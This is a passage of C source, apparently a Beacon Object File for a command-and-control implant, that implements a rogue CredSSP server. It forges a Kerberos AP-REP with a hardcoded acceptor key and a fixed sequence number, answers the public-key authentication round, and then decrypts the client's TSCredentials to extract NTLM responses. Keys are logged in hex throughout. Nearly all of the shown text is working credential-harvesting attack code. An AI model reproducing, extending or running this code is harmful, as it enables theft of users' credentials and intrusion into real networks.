    MSVCRT$memcpy(&ctime, &auth->client_time, sizeof(KERB_TIME));
    int32_t cusec = auth->client_usec;

    uint32_t initSeq = 0;
    if (auth->bit_mask & KERB_AUTHENTICATOR_sequence_number_present) {
        uint32_t slen = auth->sequence_number.length;
        const uint8_t* sval = auth->sequence_number.value;
        if (sval && slen > 0 && slen <= 4) {
            for (uint32_t i = 0; i < slen; ++i) {
                initSeq = (initSeq << 8) | sval[i];
            }
        }
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: initiator seq=%u", initSeq);
    DgKrbFreeAuthenticator(auth);
    DgBufFree(&tktKeyBuf);
    DgBufFree(&sessionKeyBuf);

    //9 set up acceptor subkey
    ctx->acceptorEtype = initKeyEtype;
    ctx->acceptorSubkeyLen = (ctx->acceptorEtype == 18) ? 32 : 16;
    MSVCRT$memcpy(ctx->acceptorSubkey, FIXED_ACCEPTOR_KEY, ctx->acceptorSubkeyLen);

    ctx->seqNum = 0x12345678ULL;
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: using fixed seqNum=0x%08X (initSeq was %u)",
        (unsigned)ctx->seqNum, initSeq);

    DgCredsspSetContext(ctx->acceptorEtype, ctx->acceptorSubkey, ctx->acceptorSubkeyLen);

    //10 build EncAPRepPart
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: acceptorSubkey etype=%d len=%u",
        ctx->acceptorEtype, ctx->acceptorSubkeyLen);
    DgLogHex("accSubkey", ctx->acceptorSubkey, ctx->acceptorSubkeyLen, 16);

    KERB_ENCRYPTED_AP_REPLY encApRep;
    MSVCRT$memset(&encApRep, 0, sizeof(encApRep));
    encApRep.bit_mask = KERB_ENCRYPTED_AP_REPLY_subkey_present | KERB_ENCRYPTED_AP_REPLY_sequence_number_present;
    MSVCRT$memcpy(&encApRep.client_time, &ctime, sizeof(KERB_TIME));
    encApRep.client_usec = cusec;
    encApRep.subkey.keytype = ctx->acceptorEtype;
    encApRep.subkey.keyvalue.length = ctx->acceptorSubkeyLen;
    encApRep.subkey.keyvalue.value = ctx->acceptorSubkey;
    encApRep.sequence_number = (uint32_t)ctx->seqNum;

    DG_BUFFER encApRepDer = {0};
    if (!DgKrbEncodeEncryptedApReply(&encApRep, &encApRepDer)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round2: failed to encode EncAPRepPart");
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: EncAPRepPart len=%d", encApRepDer.length);
    DgLogBuf("EncAPRepPart", &encApRepDer, 32);

    //11 encrypt EncAPRepPart
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: encrypting AP-REP with tktKey etype=%d ku=%d keyLen=%d plainLen=%d",
        tktKeyEtype, KU_ApRepEncryptedPart, tktKeyLen, encApRepDer.length);
    DgLogHex("R2 tktKey", tktKey, tktKeyLen, 16);

    DG_BUFFER encKeyBuf = {0};
    DgBufInit(&encKeyBuf, tktKeyLen);
    DgBufAppend(&encKeyBuf, tktKey, tktKeyLen);

    DG_BUFFER encApRepCipher = {0};
    if (!DgKrbEncrypt(tktKeyEtype, KU_ApRepEncryptedPart, &encKeyBuf, &encApRepDer, &encApRepCipher)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round2: failed to encrypt EncAPRepPart");
        DgBufFree(&encApRepDer);
        DgBufFree(&encKeyBuf);
        return FALSE;
    }
    DgBufFree(&encApRepDer);
    DgBufFree(&encKeyBuf);

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: AP-REP enc-part cipher len=%u", encApRepCipher.length);
    DgLogBuf("R2 cipher", &encApRepCipher, 16);

    //12 build AP-REP
    KERB_AP_REPLY apRep;
    MSVCRT$memset(&apRep, 0, sizeof(apRep));
    apRep.version = 5;
    apRep.message_type = 15;
    apRep.encrypted_part.encryption_type = tktKeyEtype;
    apRep.encrypted_part.cipher_text.length = encApRepCipher.length;
    apRep.encrypted_part.cipher_text.value = encApRepCipher.data;

    DG_BUFFER apRepDer = {0};
    if (!DgKrbEncodeApReply(&apRep, &apRepDer)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round2: failed to encode AP-REP");
        DgBufFree(&encApRepCipher);
        return FALSE;
    }
    DgBufFree(&encApRepCipher);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: AP-REP len=%d", apRepDer.length);

    //13 wrap in GSS
    DG_BUFFER gssApRep = {0};
    if (!DgServerWrapGssIct(&apRepDer, 0x0200, TRUE, &gssApRep)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round2: failed to wrap AP-REP in GSS");
        DgBufFree(&apRepDer);
        return FALSE;
    }
    DgBufFree(&apRepDer);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: GSS AP-REP len=%d", gssApRep.length);
    DgLogBuf("GssApRep", &gssApRep, 32);

    //14 compute MechListMIC
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: mechlistDer.len=%d acceptorKeyLen=%d seqNum=%llu",
        ctx->mechlistDer.length, ctx->acceptorSubkeyLen, (unsigned long long)ctx->seqNum);
    DgLogBuf("mechlist", &ctx->mechlistDer, 16);
    DgLogHex("acceptorKey", ctx->acceptorSubkey, ctx->acceptorSubkeyLen, 16);

    DG_BUFFER mic = {0};
    if (ctx->mechlistDer.length > 0) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: calling DgServerComputeMic");
        if (!DgServerComputeMic(ctx, &ctx->mechlistDer, &mic)) {
            BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: MIC computation failed (continuing without)");
        } else {
            BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: MIC len=%d", mic.length);
            DgLogBuf("MIC", &mic, 28);
        }
    } else {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: no mechlist, skipping MIC");
    }

    //15 build SPNEGO NegTokenResp
    DG_BUFFER negTokenResp = {0};
    if (!DgServerBuildNegTokenResp(1, &gssApRep, mic.length > 0 ? &mic : NULL, FALSE, &negTokenResp)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round2: failed to build NegTokenResp");
        DgBufFree(&gssApRep);
        DgBufFree(&mic);
        return FALSE;
    }
    DgBufFree(&gssApRep);
    DgBufFree(&mic);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: NegTokenResp len=%d", negTokenResp.length);
    DgLogBuf("NegTokenResp", &negTokenResp, 32);

    //16w rap in TSRequest
    if (!DgServerBuildTsRequestWithNego(&negTokenResp, output)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round2: failed to build TSRequest");
        DgBufFree(&negTokenResp);
        return FALSE;
    }
    DgBufFree(&negTokenResp);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round2: output len=%d", output->length);
    DgLogBuf("TSRequest", output, 32);

    return TRUE;
}


//round 3 pubkeyauth

BOOL DgServerRound3(
    DG_SERVER_CTX* ctx,
    const DG_BUFFER* input,
    const DG_BUFFER* certPubKey,
    DG_BUFFER* output)
{
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round3: entering");
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round3: ctx=%p input=%p certPubKey=%p output=%p",
        (void*)ctx, (void*)input, (void*)certPubKey, (void*)output);

    if (!input || !input->data) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round3: input is NULL!");
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round3: input len=%u", input->length);

    if (!certPubKey || !certPubKey->data) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round3: certPubKey is NULL!");
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round3: certPubKey len=%u", certPubKey->length);

    DgBufClear(output);
    ctx->currentRound = 3;

    TSRequest* ts = NULL;
    if (!DgTsDecodeRequest(input->data, input->length, &ts) || !ts) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round3: TSRequest decode failed");
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round3: TSRequest decoded ok");

    DG_BUFFER clientNonce = {0};
    if (ts->ClientNonce.value && ts->ClientNonce.length > 0) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round3: ClientNonce len=%u", ts->ClientNonce.length);
        DgBufInit(&clientNonce, ts->ClientNonce.length);
        DgBufAppend(&clientNonce, ts->ClientNonce.value, ts->ClientNonce.length);
        DgLogBuf("R3 nonce", &clientNonce, 16);
    } else {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round3: no ClientNonce in TSRequest");
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round3: calling BindingHash clientNonce=%u certPubKey=%u",
        clientNonce.length, certPubKey->length);

    DG_BUFFER bhServer = {0};
    if (!DgCredsspBindingHash(
            clientNonce.data, clientNonce.length,
            certPubKey->data, certPubKey->length,
            FALSE, &bhServer)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round3: BindingHash failed");
        DgBufFree(&clientNonce);
        DgTsFreeRequest(ts);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round3: BindingHash ok, len=%u", bhServer.length);
    DgLogBuf("R3 bhash", &bhServer, 32);

    DgCredsspInitSeq(0x12345679ULL);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round3: encrypting reply, etype=%d keyLen=%u seqNum=0x12345679",
        ctx->acceptorEtype, ctx->acceptorSubkeyLen);

    DG_BUFFER pubKeyReply = {0};
    if (!DgCredsspEncryptPubKeyAuthReply(
            ctx->acceptorEtype,
            ctx->acceptorSubkey, ctx->acceptorSubkeyLen,
            bhServer.data,
            &pubKeyReply)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round3: encrypt reply failed");
        DgBufFree(&bhServer);
        DgBufFree(&clientNonce);
        DgTsFreeRequest(ts);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round3: encrypted reply len=%u", pubKeyReply.length);
    DgLogBuf("R3 wrap", &pubKeyReply, 32);

    BOOL ok = DgServerBuildTsRequestWithPubKey(&pubKeyReply, output);
    if (ok) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round3: TSRequest len=%u", output->length);
        DgLogBuf("R3 TSReq", output, 16);
    }

    DgBufFree(&pubKeyReply);
    DgBufFree(&bhServer);
    DgBufFree(&clientNonce);
    DgTsFreeRequest(ts);

    return ok;
}


//round 4: authinfo -> ntlm extraction

BOOL DgServerRound4(
    DG_SERVER_CTX* ctx,
    const DG_BUFFER* input,
    DG_BUFFER* ntResponseOut)
{
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round4: entering, input len=%u", input ? input->length : 0);
    DgBufClear(ntResponseOut);
    ctx->currentRound = 4;

    TSRequest* ts = NULL;
    if (!DgTsDecodeRequest(input->data, input->length, &ts) || !ts) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round4: DgTsDecodeRequest failed");
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round4: TSRequest decoded, Flags=0x%X", ts->Flags);

    if (!(ts->Flags & TSREQUEST_HAS_AUTHINFO) ||
        !ts->AuthInfo.value || ts->AuthInfo.length == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round4: no AuthInfo (Flags=0x%X len=%u)",
            ts->Flags, ts->AuthInfo.length);
        DgTsFreeRequest(ts);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round4: AuthInfo len=%u", ts->AuthInfo.length);

    DG_BUFFER authInfoPlain = {0};
    if (!DgCredsspDecryptAuthInfo(
            ctx->acceptorEtype,
            ctx->acceptorSubkey, ctx->acceptorSubkeyLen,
            ts->AuthInfo.value, ts->AuthInfo.length,
            &authInfoPlain)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round4: DgCredsspDecryptAuthInfo failed");
        DgTsFreeRequest(ts);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round4: AuthInfo decrypted, plain len=%u", authInfoPlain.length);

    TSCredentials* creds = NULL;
    if (!DgTsDecodeCredentials(authInfoPlain.data, authInfoPlain.length, &creds) || !creds) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Round4: DgTsDecodeCredentials failed");
        DgBufFree(&authInfoPlain);
        DgTsFreeRequest(ts);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Round4: TSCredentials decoded ok");

    BOOL ok = DgNtlmExtractFromTSCredentials(creds, ctx->tssspCtxHigh, ntResponseOut);

    DgTsFreeCredentials(creds);
    DgBufFree(&authInfoPlain);
    DgTsFreeRequest(ts);

    return ok;
}

